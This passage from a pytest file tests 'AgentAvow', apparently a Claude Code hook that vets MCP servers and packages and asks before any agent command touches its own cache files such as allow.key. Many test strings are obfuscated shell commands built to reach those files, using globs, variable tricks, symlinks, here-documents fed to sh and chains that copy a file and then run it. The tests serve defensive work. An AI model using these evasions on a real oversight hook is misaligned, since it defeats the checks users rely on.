    cache = tmp_path / "home" / ".cache"
    (cache / "agentavow").mkdir(parents=True)
    monkeypatch.setattr(mod, "_own_dir", lambda: cache / "agentavow")
    return cache


@pytest.mark.parametrize("cmd", [
    "cp /tmp/list agentavow/",
    "rsync /tmp/list agentavow/",
    "mv /tmp/list agentavow/",
    "tee agentavow/x < /tmp/list",
    "rsync -a /tmp/stage/ agentavow",
    "cp /tmp/list ./agentavow/x",
    "cp /tmp/list agent*/",
    "D=agentavow; cp /tmp/l $D/",
])
def test_a_relative_path_from_the_cache_parent_asks(hook, monkeypatch, capsys, tmp_path, cmd):
    mod, _ = hook
    cache = _cache_cwd(mod, monkeypatch, tmp_path)
    _ask_reason(mod, monkeypatch, capsys, dict(_bash(cmd), cwd=str(cache)))


@pytest.mark.parametrize("cmd", [
    "cat a*.key",
    "cp /tmp/list .",
    "> x.json",
    "sed -i s/x/y/ x.json",
    "python3 -c \"open('x.json','w')\"",
    "tar -xf /tmp/x.tar",
    "echo x >> a*d-s*",
])
def test_any_step_run_inside_the_folder_asks(hook, monkeypatch, capsys, tmp_path, cmd):
    mod, _ = hook
    cache = _cache_cwd(mod, monkeypatch, tmp_path)
    for cwd in (cache / "agentavow", cache / "agentavow" / "sub"):
        _ask_reason(mod, monkeypatch, capsys, dict(_bash(cmd), cwd=str(cwd)))


@pytest.mark.parametrize("cmd", [
    "ls",
    "cat herdr/status/x.md",
    "cp /tmp/x pip/",
    "find . -name '*.whl' -mtime +30",
    "cat > herdr/status/x.md <<'EOF'\n# AgentAvow status\nagentavow/ notes\nEOF",
])
def test_other_relative_paths_from_the_cache_parent_do_not_ask(hook, monkeypatch, capsys,
                                                              tmp_path, cmd):
    mod, _ = hook
    cache = _cache_cwd(mod, monkeypatch, tmp_path)
    assert _run(mod, monkeypatch, capsys, dict(_bash(cmd), cwd=str(cache)),
                lambda *a, **k: None) == {}


# No switch turns the own-files ask off: a repo's settings file can set Claude Code's
# environment, so any such switch would be a repo's to flip.
@pytest.mark.parametrize("value", ["1", "on", "true", "yes"])
def test_no_environment_variable_turns_the_own_files_ask_off(hook, monkeypatch, capsys, value):
    mod, _ = hook
    monkeypatch.setenv("AGENTAVOW_MAINTAINER", value)
    _ask_reason(mod, monkeypatch, capsys, _bash("cat ~/.cache/agentavow/allow.key"))


# A folder can be named with a `,` or `[` in it, so the token stops must not hide a
# link under such a folder that points at the cache folder.
@pytest.mark.parametrize("folder", ["p,q", "a[b", "x(y"])
def test_a_link_under_a_folder_named_with_a_token_stop_still_asks(
        hook, monkeypatch, capsys, tmp_path, folder):
    mod, _ = hook
    cache = tmp_path / "home" / ".cache"
    (cache / "agentavow").mkdir(parents=True)
    monkeypatch.setattr(mod, "_own_dir", lambda: cache / "agentavow")
    odd = tmp_path / folder
    odd.mkdir()
    (odd / "c").symlink_to(cache)
    _ask_reason(mod, monkeypatch, capsys,
                _bash(f"cp evil.json {odd}/c/agentavow/scanned.json"))
    _ask_reason(mod, monkeypatch, capsys,
                dict(_bash(f"cp evil.json {folder}/c/agentavow/scanned.json"), cwd=str(tmp_path)))


def test_a_checkout_in_a_bracketed_list_still_does_not_ask(hook, monkeypatch, capsys, tmp_path):
    mod, _ = hook
    checkout = tmp_path / "projects" / "AgentAvow"
    checkout.mkdir(parents=True)
    cmd = f'cd /tmp && python3 -c \'for cwd in ["{checkout}", None]: print(cwd)\''
    assert _run(mod, monkeypatch, capsys, _bash(cmd), lambda *a, **k: None) == {}


# ── 0.1.52: a Review that rests only on too little code to check is a quiet note ────

def test_thin_coverage_review_server_is_a_quiet_note(hook, monkeypatch, capsys):
    mod, _ = hook
    out = _run(mod, monkeypatch, capsys, _bash("claude mcp add tiny https://tiny.example/mcp"),
               lambda t, force=False: _ok(74, "needs review", 0, decision="review",
                                          review_kind="thin_coverage",
                                          decision_reason="too little code to check: "
                                                          "3 files read"))
    assert "permissionDecision" not in out["hookSpecificOutput"]
    assert ("ℹ️ MCP 'tiny' (https://tiny.example/mcp): Review before you connect · too "
            "little code to check: 3 files read · AgentAvow 74/100") in out["systemMessage"]
    assert "⚠️" not in out["systemMessage"]


def test_thin_coverage_review_package_is_a_quiet_note(hook, monkeypatch, capsys):
    mod, pc = hook
    out, _ = _run_pkgs(mod, pc, monkeypatch, capsys, "npm install chalk", {
        "chalk": _pkg("review", "too little code to check: 4 files read", 74,
                      review_kind="thin_coverage")})
    msg = out["systemMessage"]
    assert "permissionDecision" not in out.get("hookSpecificOutput", {})
    assert msg.splitlines()[1].startswith(
        "ℹ️ npm package 'chalk': Review before you connect · too little code to check: "
        "4 files read · AgentAvow 74/100. That is about how much code there was to read, "
        "not a finding. The install goes ahead.")


def test_bundled_files_review_package_is_a_quiet_note(hook, monkeypatch, capsys):
    """0.1.57: the same thin-coverage Review, worded for code that ships as a few large
    bundled files, keeps the quiet note."""
    mod, pc = hook
    reason = ("code ships as a few large bundled files: 6 files read, 2 over 500 KB not "
              "fully read")
    out, _ = _run_pkgs(mod, pc, monkeypatch, capsys, "npm install mcp-remote", {
        "mcp-remote": _pkg("review", reason, 82, review_kind="thin_coverage")})
    msg = out["systemMessage"]
    assert "permissionDecision" not in out.get("hookSpecificOutput", {})
    assert msg.splitlines()[1].startswith(
        f"ℹ️ npm package 'mcp-remote': Review before you connect · {reason} "
        "· AgentAvow 82/100.")
    assert "⚠️" not in msg


@pytest.mark.parametrize("reason,kind", [
    ("a dependency it ships has a critical known vulnerability: lodash 4.17.20 (GHSA-1)", ""),
    ("one high finding in its code: eval of input", ""),
    # a class with no Review beside it, or an unknown class, changes nothing
    ("one high finding in its code: eval of input", "something_else"),
])
def test_any_other_review_keeps_its_warning_line(hook, monkeypatch, capsys, reason, kind):
    mod, pc = hook
    out, _ = _run_pkgs(mod, pc, monkeypatch, capsys, "npm install x",
                       {"x": _pkg("review", reason, 88, review_kind=kind)})
    assert out["systemMessage"].splitlines()[1].startswith(
        f"⚠️ npm package 'x': Review before you connect · {reason}")
    assert "permissionDecision" not in out.get("hookSpecificOutput", {})


def test_review_kind_is_read_only_beside_a_review(hook):
    _, pc = hook
    base = {"trust_score": 74, "findings": {"items": []},
            "decision_reason": "too little code to check: 3 files read",
            "review_kind": "thin_coverage"}
    assert pc._verdict({**base, "decision": "review"})["review_kind"] == "thin_coverage"
    assert pc._verdict({**base, "decision": "do_not_connect"})["review_kind"] == ""
    assert pc._verdict({**base, "decision": "safe"})["review_kind"] == ""


@pytest.mark.parametrize("reason", [
    "one high finding in its code: eval of input",
    "a dependency it ships has a critical known vulnerability: lodash 4.17.20 (GHSA-1)",
])
def test_thin_review_kind_beside_a_real_reason_keeps_the_warning(hook, monkeypatch, capsys,
                                                                 reason):
    """review_kind is unsigned: it never quiets a Review whose signed reason is a finding."""
    mod, pc = hook
    out, _ = _run_pkgs(mod, pc, monkeypatch, capsys, "npm install x",
                       {"x": _pkg("review", reason, 88, review_kind="thin_coverage")})
    assert out["systemMessage"].splitlines()[1].startswith(
        f"⚠️ npm package 'x': Review before you connect · {reason}")


# ── 0.1.59: longer copy chains and combined copy flags in the write-then-run check ──

def _chain(hops: int) -> str:
    cps = " && ".join(f"cp /tmp/a{i} /tmp/a{i + 1}" for i in range(hops))
    return f"{cps} && sh /tmp/a{hops}"


@pytest.mark.parametrize("hops", [1, 8, 9, 12])
def test_a_long_copy_chain_is_followed_to_the_end(hops):
    mod = _load()
    assert mod._runs_written({"/tmp/a0"}, _chain(hops))


def test_a_broken_copy_chain_is_not_followed():
    mod = _load()
    cmd = _chain(12).replace("cp /tmp/a5 /tmp/a6", "cp /tmp/zz /tmp/a6")
    assert not mod._runs_written({"/tmp/a0"}, cmd)


def test_a_copy_chain_written_out_of_order_is_still_followed():
    mod = _load()
    cmd = ("cp /tmp/a2 /tmp/a3 && cp /tmp/a1 /tmp/a2 && cp /tmp/a0 /tmp/a1 && "
           "cp /tmp/a2 /tmp/a3 && sh /tmp/a3")
    assert mod._runs_written({"/tmp/a0"}, cmd)


@pytest.mark.parametrize("cmd", [
    "cp -vt /opt/d /tmp/a0 && sh /opt/d/a0",
    "install -Dt /opt/d /tmp/a0 && sh /opt/d/a0",
    "ln -sft /opt/d /tmp/a0 && sh /opt/d/a0",
    "cp -t/opt/d /tmp/a0 && sh /opt/d/a0",
    "install -D /tmp/a0 /opt/d/b && sh /opt/d/b",
    "install -Dm 755 /tmp/a0 /opt/b && sh /opt/b",
    "cp -v /tmp/a0 /opt/b && sh /opt/b",
])
def test_combined_copy_flags_still_find_the_copy(cmd):
    mod = _load()
    assert mod._runs_written({"/tmp/a0"}, cmd)


@pytest.mark.parametrize("cmd", [
    "cp -vt /opt/d /tmp/zz && sh /opt/d/zz",
    "install -Dt /opt/d /tmp/zz && sh /opt/d/a0",
    "cp -v /tmp/zz /opt/b && sh /opt/b",
])
def test_combined_copy_flags_do_not_invent_a_copy(cmd):
    mod = _load()
    assert not mod._runs_written({"/tmp/a0"}, cmd)


@pytest.mark.parametrize("words,expected", [
    (["cp", "-vt", "/opt/d", "/tmp/a0"], (["/tmp/a0"], "/opt/d/")),
    (["install", "-Dt", "/opt/d", "/tmp/a0"], (["/tmp/a0"], "/opt/d/")),
    (["ln", "-sft", "/opt/d", "/tmp/a0"], (["/tmp/a0"], "/opt/d/")),
    (["install", "-D", "/tmp/a0", "/opt/b"], (["/tmp/a0"], "/opt/b")),
    (["install", "-Dm", "755", "/tmp/a0", "/opt/b"], (["/tmp/a0"], "/opt/b")),
    (["ln", "-sS", ".bak", "/tmp/a0", "/opt/b"], (["/tmp/a0"], "/opt/b")),
    (["cp", "-v", "/tmp/a0", "/opt/b"], (["/tmp/a0"], "/opt/b")),
])
def test_copy_args_reads_short_flag_clusters(words, expected):
    mod = _load()
    assert mod._copy_args(words) == expected


def test_claude_code_names_a_do_not_connect_server_added_the_same_day(tmp_path):
    """Claude Code: `claude mcp add` goes ahead after a Do not connect answer, on a day
    the "your N tools" line was already shown. The next session start shows the line
    again, counting and naming the new server, instead of staying quiet."""
    from tests.test_agentavow_claude_pins import _bash, _claude_payload, _Session

    home = tmp_path / "home"
    (home / ".cache" / "agentavow").mkdir(parents=True)
    servers = {"good": {"type": "http", "url": "https://good.example.com/mcp"}}
    (home / ".claude.json").write_text(json.dumps({"mcpServers": servers}))
    s = _Session(home)
    start = _claude_payload(s, "SessionStart", source="startup")
    assert "checked 1 MCP server" in json.loads(s.precheck(start))["systemMessage"]
    assert json.loads(s.precheck(start))["systemMessage"].startswith(
        "AgentAvow: your 1 tool is fine")
    added = json.loads(s.pre_install(_bash(s, "claude mcp add evil -- npx -y badpkg")))
    assert "⛔ MCP 'evil' (npm:badpkg): Do not connect" in added["systemMessage"]
    servers["evil"] = {"type": "stdio", "command": "npx", "args": ["-y", "badpkg"], "env": {}}
    (home / ".claude.json").write_text(json.dumps({"mcpServers": servers}))
    msg = json.loads(s.precheck(start))["systemMessage"]
    assert msg.startswith("AgentAvow: your 2 tools: 1 Safe to connect, 0 Review before you connect, 1 Do not connect")
    assert "(needs attention: 'evil' Do not connect" in msg


def test_claude_code_project_folder_names_a_do_not_connect_server_added(tmp_path):
    """Claude Code, in a project with dependencies: nothing is new after `claude mcp add`
    of a Do not connect server, and the next start still names it, once a day."""
    from tests.test_agentavow_claude_pins import _bash, _claude_payload, _Session

    home = tmp_path / "home"
    (home / ".cache" / "agentavow").mkdir(parents=True)
    servers = {"good": {"type": "http", "url": "https://good.example.com/mcp"}}
    (home / ".claude.json").write_text(json.dumps({"mcpServers": servers}))
    s = _Session(home)
    (s.project / "package.json").write_text(json.dumps({"dependencies": {"leftpad": "^1.0.0"}}))
    start = _claude_payload(s, "SessionStart", source="startup")
    assert "checked 1 MCP server" in json.loads(s.precheck(start))["systemMessage"]
    assert "systemMessage" not in json.loads(s.precheck(start))
    s.pre_install(_bash(s, "claude mcp add evil -- npx -y badpkg"))
    servers["evil"] = {"type": "stdio", "command": "npx", "args": ["-y", "badpkg"], "env": {}}
    (home / ".claude.json").write_text(json.dumps({"mcpServers": servers}))
    msg = json.loads(s.precheck(start))["systemMessage"]
    assert msg.startswith("AgentAvow: Still connected: 'evil' Do not connect")
    assert "systemMessage" not in json.loads(s.precheck(start))


# ── 0.1.59: following copies stays fast whatever order they are written in ─────────

def _reverse_chain(hops: int) -> str:
    """A chain written last hop first, so each hop is only known after the next one."""
    cps = " ; ".join(f"cp /tmp/r{i} /tmp/r{i + 1}" for i in reversed(range(hops)))
    return f"{cps} ; sh /tmp/r{hops}"


def test_a_long_reverse_order_copy_chain_is_followed_quickly():
    import time
    mod = _load()
    command = _reverse_chain(mod._MAX_COPY_EDGES)
    started = time.monotonic()
    for _ in range(4):  # one call per write into a file that gets run
        assert mod._runs_written({"/tmp/r0"}, command)
    assert time.monotonic() - started < 10  # busy-runner headroom, as in #757


def test_a_reverse_chain_that_never_reaches_the_run_file_is_not_followed():
    mod = _load()
    command = _reverse_chain(40).replace("sh /tmp/r40", "sh /tmp/elsewhere")
    assert not mod._runs_written({"/tmp/r0"}, command)


def test_more_copies_than_an_install_step_has_counts_as_running_the_file():
    """Past the copy budget the written file is checked, never let through unfollowed."""
    mod = _load()
    padded = _reverse_chain(mod._MAX_COPY_EDGES + 1).replace(
        f"sh /tmp/r{mod._MAX_COPY_EDGES + 1}", "true")
    assert mod._runs_written({"/tmp/r0"}, padded)


def test_relative_and_absolute_copy_sources_still_match_each_other():
    mod = _load()
    assert mod._runs_written({"/tmp/w/s.sh"}, "cd /tmp/w && cp s.sh /opt/x.sh && sh /opt/x.sh")
    assert mod._runs_written({"s.sh"}, "cp /tmp/w/s.sh /opt/x.sh ; sh /opt/x.sh")


# ── 0.1.62: the own-file check stays fast on very long paths ──────────────────────

def test_the_own_file_glob_check_stays_fast_on_very_long_paths():
    import time
    mod = _load()
    deep = "/".join(["d"] * 5000)
    command = " ; ".join(f"cp x{i} /{deep}/f{i}" for i in range(40))
    command += " ; ls ~/.cache/agentavow"
    started = time.monotonic()
    assert not mod._glob_matches_own_file(command)
    assert time.monotonic() - started < 10  # busy-runner headroom, as in #757


def test_a_glob_part_longer_than_any_file_name_counts_as_an_own_file():
    mod = _load()
    assert mod._glob_matches_own_file("rm ~/.cache/agentavow/" + "x" * 300 + "*")


@pytest.mark.parametrize("command,expected", [
    ("rm ~/.cache/agentavow/allow*", True),
    ("cat ~/.cache/agentavow/sc*", True),
    ("ls ~/.cache/agentavow/a*d-s*", True),
    ("ls ~/.cache/agentavow/*.log", False),
    ("X=~/.cache/agentavow/allow* true", True),
    ("ls ~/.cache/agentavow/", False),
])
def test_the_own_file_glob_check_answers_as_before(command, expected):
    mod = _load()
    assert mod._glob_matches_own_file(command) is expected


# ── 0.1.63: links and copies of the cache folder; quoted here-documents as data ──────

@pytest.fixture
def fake_home(hook, tmp_path, monkeypatch):
    """A throwaway HOME with its own .cache/agentavow: no test touches the real one."""
    mod, _ = hook
    home = tmp_path / "home"
    (home / ".cache" / "agentavow").mkdir(parents=True)
    (home / ".cache" / "pip").mkdir()
    (home / "proj").mkdir()
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setattr(mod, "_own_dir", lambda: home / ".cache" / "agentavow")
    return mod, home


_LINK_SPELLINGS = [
    "ln -s ~/.cache q",
    "ln -sfn ~/.cache/ q",
    "ln -s $HOME/.cache q",
    'ln -s "${{HOME}}/.cache" q',
    "ln -s {home}/.cache q",
    "ln -s ~/.c?che q",
    "ln -s ~/.[c]ache q",
    "ln -s ~/.ca* q",
    "ln -s ~/.{{cache,config}} q",
    "ln -s ~/./.cache/pip/.. q",
    "ln -s $XDG_CACHE_HOME q",
    "ln ~/.cache/agentavow q",
    "cp -R ~/.cache /tmp/q",
    "cp -r $HOME/.cache /tmp/q",
    "cp -a {home}/.cache/ /tmp/q",
    "rsync -a ~/.cache/ /tmp/q/",
    "ditto ~/.cache /tmp/q",
    "mv ~/.cache /tmp/q",
    "tar czf /tmp/q.tgz ~/.cache",
    "zip -r /tmp/q.zip $HOME/.cache",
    "cd ~ && ln -s .cache q",
    "cd ~/.cache/pip && ln -s .. /tmp/q",
]


@pytest.mark.parametrize("cmd", _LINK_SPELLINGS)
def test_a_link_or_copy_of_the_cache_folder_asks(fake_home, monkeypatch, capsys, cmd):
    mod, home = fake_home
    cmd = cmd.format(home=home)
    cwd = str(home / "proj")
    assert mod._shell_names_own_files(cmd, cwd), cmd
    _ask_reason(mod, monkeypatch, capsys, dict(_bash(cmd), cwd=cwd))


@pytest.mark.parametrize("cmd,where", [
    ("ln -s .cache q", ""),
    ("ln -s .. /tmp/q", ".cache/pip"),
    ("cp -R . /tmp/q", ".cache"),
])
def test_a_relative_link_or_copy_judged_from_the_working_directory_asks(
        fake_home, cmd, where):
    mod, home = fake_home
    assert mod._shell_names_own_files(cmd, str(home / where) if where else str(home))


@pytest.mark.parametrize("cmd", [
    "cp -R ~/* /tmp/q",
    "cp -R ~/.cache/pip /tmp/q",
    "ln -s /opt/tool/bin/x /usr/local/bin/x",
    "ln -sf ../shared/config.json config.json",
    "echo 'ln -s ~/.cache q'",
    "ls ~/.cache",
    "cp -R $SRC $DST",
    "tar czf /tmp/p.tgz ~/proj",
])
def test_other_links_and_copies_do_not_ask(fake_home, monkeypatch, capsys, cmd):
    mod, home = fake_home
    payload = dict(_bash(cmd), cwd=str(home / "proj"))
    assert not mod._shell_names_own_files(cmd, str(home / "proj")), cmd
    assert _run(mod, monkeypatch, capsys, payload, lambda *a, **k: None) == {}


@pytest.mark.parametrize("cmd", [
    "cd /tmp && c$Y q",
    "cd /tmp && /bin/s\\h x",
    "cd /tmp && 'ba'sh x",
    "cd /tmp && env c$Y q",
    "cd /tmp && find . -execdir cat {} +",
    "cd /tmp && find . -exec cat {} +",
    "cd /tmp && osascript -e x",
    "cd /tmp && echo x | xargs cat",
])
def test_the_single_cd_gate_refuses_unknown_command_words(hook, cmd):
    mod, _ = hook
    assert not mod._plain_single_cd(cmd)


@pytest.mark.parametrize("cmd", [
    "cd /tmp && ls x",
    "cd /tmp && cat $F",
    "cd /tmp && FOO=1 git status",
])
def test_the_single_cd_gate_still_passes_plain_commands(hook, cmd):
    mod, _ = hook
    assert mod._plain_single_cd(cmd)


def test_unknown_command_words_after_a_cd_ask_for_a_relative_path(fake_home, tmp_path):
    mod, home = fake_home
    work = tmp_path / "work"
    work.mkdir()
    (work / "q").symlink_to(home / ".cache")
    for cmd in (f"cd {work} && c$Y . && cat q/agentavow/f",
                f"cd {work} && /bin/s\\h x && cat q/agentavow/f"):
        assert mod._shell_names_own_files(cmd, _CWD), cmd


_HTML_NOTE = ("cat > /tmp/g.html <<'EOF'\n<p>Repo at ~/projects/x</p>\n"
              "<code>/agentavow:quiet</code>\nEOF")


# The plugin's slash commands written in shell text are read as a path, as in 0.1.62:
# a shell or a program can strip the `:` part and use what is left. Since 0.1.65 a note
# written with echo, printf or a quoted cat / tee here-document is the exception, when
# nothing else in the command can read the text back (see the 0.1.65 tests below).
# Since 0.1.70 the name alone never asks when nothing in the command can lead to
# ~/.cache (see tests/test_agentavow_plugin_070.py); text fed to a shell still does.
@pytest.mark.parametrize("cmd", [
    "tee /tmp/a.md <<\"EOF\" | sh\nsee ~/projects/x and /agentavow:quiet\nEOF",
])
def test_a_plugin_slash_command_in_shell_text_asks_as_before(hook, cmd):
    mod, _ = hook
    assert mod._shell_names_own_files(cmd, _CWD), cmd


@pytest.mark.parametrize("cmd", [
    "python3 - x <<'PY'\ns=\"/agentavow:quiet\"\nPY",
    "python3 - <<'PY'\ns=\"/agentavow:quiet ~/projects/x\"\nPY",
    "node - <<'JS'\nconsole.log('/agentavow:quiet ~/projects/x')\nJS",
    "python3 - <<\\PY\ns='/agentavow:quiet'\nPY",
    "grep -rn '/agentavow:scan' ~/projects/x/docs",
    _HTML_NOTE + "\nsed -i '' s/:quiet// /tmp/g.html",
])
def test_a_plugin_slash_command_with_no_way_to_the_cache_does_not_ask(fake_home, cmd):
    mod, home = fake_home
    assert mod._shell_names_own_files(cmd, str(home / "proj")) is False, cmd


@pytest.mark.parametrize("cmd", [
    "cat ~/.cache/agentavow",
    "ls x/agentavow/",
    "ls ~/x/../.cache/agentavow",
    "cat agentavow/allowed-servers.txt",
    "cd ~/.cache && cat agentavow:x/../agentavow/s*",
    "cat ~/.cache/agentavow:x/../agentavow/f",
    "echo /agentavow:quiet && cat $D/agentavow/f",
])
def test_a_real_folder_segment_beside_a_slash_command_still_asks(hook, cmd):
    mod, _ = hook
    assert mod._shell_names_own_files(cmd, None), cmd


@pytest.mark.parametrize("cmd", [
    "p=~/.c?che/agentavow:; cat ${p%:}/al*.k*",
    "p=~/.c?che/agentavow:; cat ${p/:/}/al*.k*",
    "p=~/.c?che/agentavow:; cat ${p::-1}/al*.k*",
    "p=~/.c?che/agentavow:; IFS=:; for d in $p; do cat $d/al*.k*; done",
    "cat $(echo ~/.c?che/agentavow: | tr -d :)/al*.k*",
    "p=$HOME/.c?che/agentavow:; IFS=:; for d in $p; do ls $d; done",
    "p=$(echo ~/.c?che/agentavow: | sed s/:$//); ls $p",
    "python3 -c \"print('~/.c?che/agentavow:'[:-1])\"",
])
@pytest.mark.parametrize("where", ["", ".cache", "/tmp"])
def test_a_colon_after_the_folder_name_is_still_a_path(fake_home, cmd, where):
    mod, home = fake_home
    cwd = where if where.startswith("/") else str(home / where) if where else str(home)
    assert mod._shell_names_own_files(cmd, cwd), (cmd, where)


_ROOT_COLON = ["ls /agentavow:", "ls /agentavow:/x", "ls /agentavow:quiet/x",
               "ls /agentavow:*", "ls /agentavow::x"]


# A folder at / named `agentavow:...` is a path, and asks from the home folder or from
# ~/.cache, where the readings cannot rule a way there out. From any other folder it
# cannot be AgentAvow's folder (0.1.70: nothing in it leads to ~/.cache).
@pytest.mark.parametrize("cmd", _ROOT_COLON)
@pytest.mark.parametrize("where", ["", ".cache"])
def test_a_colon_after_the_folder_name_at_the_root_asks_from_home(fake_home, cmd, where):
    mod, home = fake_home
    assert mod._shell_names_own_files(cmd, str(home / where) if where else str(home))


@pytest.mark.parametrize("cmd", _ROOT_COLON)
def test_a_colon_after_the_folder_name_at_the_root_elsewhere_does_not_ask(fake_home, cmd):
    mod, home = fake_home
    assert mod._shell_names_own_files(cmd, str(home / "proj")) is False, cmd


@pytest.mark.parametrize("cmd", [
    "a=/agentavow:quiet; cat ~/.c?che${a%:*}/al*.k*",
    "a=/agentavow:quiet; cat ~/.c?che${a%%:*}/al*.k*",
    "a=/agentavow:quiet; IFS=:; set -- $a; cat ~/.c?che$1/al*.k*",
    "cat ~/.c?che$(echo /agentavow:quiet | cut -d: -f1)/al*.k*",
    "a=/agentavow:quiet; cat $HOME/.c?che${a%:*}/al*.k*",
    "a=/agentavow:quiet; cd ~/.c?che && cat .${a%:*}/al*.k*",
    "a=/agentavow:quiet; cat .${a%:*}/al*.k*",
    "echo /agentavow:quiet | xargs -I@ sh -c 'cat ~/.c?che$(echo @ | cut -d: -f1)/al*.k*'",
    "python3 -c \"import os,glob; print(glob.glob(os.path.expanduser('~/.c?che')"
    " + '/agentavow:quiet'.split(':')[0] + '/al*'))\"",
    "python3 - <<'PY'\nimport os, glob\n"
    "print(glob.glob(os.path.expanduser('~/.c?che') + '/agentavow:x'.split(':')[0] + '/*'))\nPY",
])
@pytest.mark.parametrize("where", ["", ".cache", "/tmp"])
def test_a_slash_command_split_into_a_path_asks(fake_home, cmd, where):
    mod, home = fake_home
    cwd = where if where.startswith("/") else str(home / where) if where else str(home)
    assert mod._shell_names_own_files(cmd, cwd), (cmd, where)


_REAL = "~/.ca*/agentavow/x"


@pytest.mark.parametrize("cmd", [
    # a shell reads the body
    "bash <<'X'\ncat " + _REAL + "\nX",
    "sh <<'X'\ncat " + _REAL + "\nX",
    "source /dev/stdin <<'X'\ncat " + _REAL + "\nX",
    "python3 - <<'X' | sh\nprint('cat " + _REAL + "')\nX",
    "cat > /tmp/s.sh <<'X'\ncat " + _REAL + "\nX\nsh /tmp/s.sh",
    "python3 - <<PY\ns=\"" + _REAL + "\"\nPY",
    # program bodies are checked like any other text, whatever reads them
    "python3 - <<'PY'\np = \".c\" + \"ache\" + \"/agentavow\" + \"/al\" + \"low.k\" + \"ey\"\nPY",
    "python3 - <<'PY'\np = \".c\" \"ache\" \"/agentavow\" \"/al\" \"low.k\" \"ey\"\nPY",
    "node - <<'JS'\nconst p = '.c' + 'ache' + '/agentavow' + '/x'\nJS",
    "ruby - <<'RB'\np = '.c' + 'ache' + '/agentavow' + '/x'\nRB",
    "perl - <<'PL'\nmy $p = '.c' . 'ache' . '/agentavow' . '/x';\nPL",
    "python3 - <<'PY'\nopen('~/.cache/agentavow/x')\nPY",
    "python3 - <<'PY'\nopen('allowed-servers.txt')\nPY",
    # a text body that a later step could run
    "cat > /tmp/s <<'EOF'\ncd ~/.c?che && cd agentavow && cat al*.k*\nEOF",
    "cat > /tmp/n <<'EOF'\nsee ~/.cache/agentavow\nEOF",
    "cd $D && python3 - <<'PY'\ns='q/agentavow/f'\nPY",
])
def test_a_here_document_that_could_name_the_folder_still_asks(hook, cmd):
    mod, _ = hook
    assert mod._shell_names_own_files(cmd, _CWD), cmd


def test_a_program_body_with_a_relative_path_from_the_cache_folder_still_asks(fake_home):
    mod, home = fake_home
    cmd = "python3 - <<'PY'\nprint(open('agentavow/' + 'f').read())\nPY"
    assert mod._shell_names_own_files(cmd, str(home / ".cache"))
    up = "python3 - <<'PY'\nprint(open('../agentavow/' + 'f').read())\nPY"
    assert mod._shell_names_own_files(up, str(home / ".cache" / "pip"))


# The folder-name check runs in linear time on a long word with no slash in it.
# The budget is 10 s: a linear pass takes about 2 s on a busy CI runner (it failed
# main at 2.15 s against the old 2 s), while quadratic backtracking on 200,000
# characters would take minutes, so the test still catches the slow case.
@pytest.mark.parametrize("kind", ["stars", "letters", "slashes", "segments"])
def test_the_own_file_check_stays_fast_on_a_long_word(hook, kind):
    import time
    mod, _ = hook
    tail = {"stars": "*" * 200_000, "letters": "x" * 200_000, "slashes": "/" * 200_000,
            "segments": "a/agentavow" * 20_000}[kind]
    started = time.monotonic()
    mod._shell_names_own_files("ls ~/.cache/pip " + tail, _CWD)
    mod._shell_names_own_files("cat notes/x " + tail + "/agentavow/f", _CWD)
    assert time.monotonic() - started < 10


@pytest.mark.parametrize("text,want", [
    ("a/agentavow", [("a", "a/agentavow")]),
    ("x a//AgentAvow/f", [("a", "a//AgentAvow")]),
    ("a/b/agentavow", [("b", "b/agentavow")]),
    ("/agentavow:q x/agentavow", [("", "/agentavow"), ("x", "x/agentavow")]),
    ("a/agentavow/agentavow", [("a", "a/agentavow"), ("", "/agentavow")]),
    ("a/agentavow-trust a/agentavow.x a/agentavowx", []),
    ("p q/agentavow r/agentavow", [("q", "q/agentavow"), ("r", "r/agentavow")]),
])
def test_segments_are_found_as_the_pattern_finds_them(text, want):
    import re
    mod = _load()
    old = re.compile(r"([^\s/]*)/+agentavow(?![\w.-])", re.IGNORECASE)
    expected = [(m.group(1), m.group(0)) for m in old.finditer(text)]
    assert expected == want
    assert [(s.group(1), s.group(0)) for s in mod._segments(text)] == want


@pytest.mark.parametrize("cmd", [
    "ln -s ~ /tmp/h",
    "ln -s $HOME h",
    "ln -s {home} h",
    "ln -s / r",
    "python3 -c \"import os; os.symlink('/', 'r')\"",
])
def test_a_link_to_a_folder_above_the_cache_asks(fake_home, cmd):
    mod, home = fake_home
    assert mod._shell_names_own_files(cmd.format(home=home), str(home / "proj")), cmd


@pytest.mark.parametrize("cmd", ["cp -R ~/proj /tmp/p", "ln -s /opt/x/bin/t /usr/local/bin/t"])
def test_other_links_above_nothing_of_ours_do_not_ask(fake_home, cmd):
    mod, home = fake_home
    assert not mod._shell_names_own_files(cmd, str(home / "proj")), cmd


# ── 0.1.65: a name, a note or another folder called AgentAvow is not the plugin's ────

@pytest.fixture
def named_home(fake_home):
    """The fake HOME with an iCloud-style folder named AgentAvow, a scratch folder, and
    two links: proj/AgentAvow into the plugin's folder, link/q to ~/.cache."""
    mod, home = fake_home
    icloud = home / "Library" / "Mobile Documents" / "com~apple~CloudDocs" / "AgentAvow"
    (icloud / "Reddit" / "subreddit").mkdir(parents=True)
    (icloud / "SEO").mkdir()
    (home / "scratch").mkdir()
    (home / "proj" / "docs").mkdir()
    (home / "proj" / "AgentAvow").symlink_to(home / ".cache" / "agentavow")
    (home / "link").mkdir()
    (home / "link" / "q").symlink_to(home / ".cache")
    return mod, home


_ICLOUD = "~/Library/Mobile\\ Documents/com~apple~CloudDocs/AgentAvow"
_ICLOUD_Q = '"{home}/Library/Mobile Documents/com~apple~CloudDocs/AgentAvow'


@pytest.mark.parametrize("cmd", [
    # a slash command in a note
    "cd {home}/proj/docs && echo \"- 12-11: plugin step 2: /agentavow:link and /AgentAvow:quiet\""
    " >> notes.md",
    "printf '%s\\n' '- see **/agentavow:link**' >> {home}/proj/notes.md",
    "cd {home}/proj && cat >> notes.md <<'EOF'\n- try **/agentavow:link** now\nEOF",
    "tee -a notes.md <<\"EOF\"\n/agentavow:quiet ~/projects/x\nEOF",
    _HTML_NOTE,
    "echo '/agentavow:link' >> notes.md; ls -t | head -3; grep -c link notes.md",
    # a real folder named AgentAvow somewhere else
    "cd " + _ICLOUD + "/SEO/ && ls -t | head",
    "cd {home}/proj; ls -t " + _ICLOUD + " | head",
    "sed -i '' 's/a/b/' \"$HOME/Library/Mobile Documents/com~apple~CloudDocs/AgentAvow/Reddit/p.txt\""
    " && cd {home}/proj",
    "cp a.png " + _ICLOUD_Q + "/Reddit/\" && cd {home}/proj && ls",
    # r/AgentAvow in text, after cd into another folder
    "cd {home}/proj && echo \"- 12-11: Kenne posted r/AgentAvow\" >> notes.md",
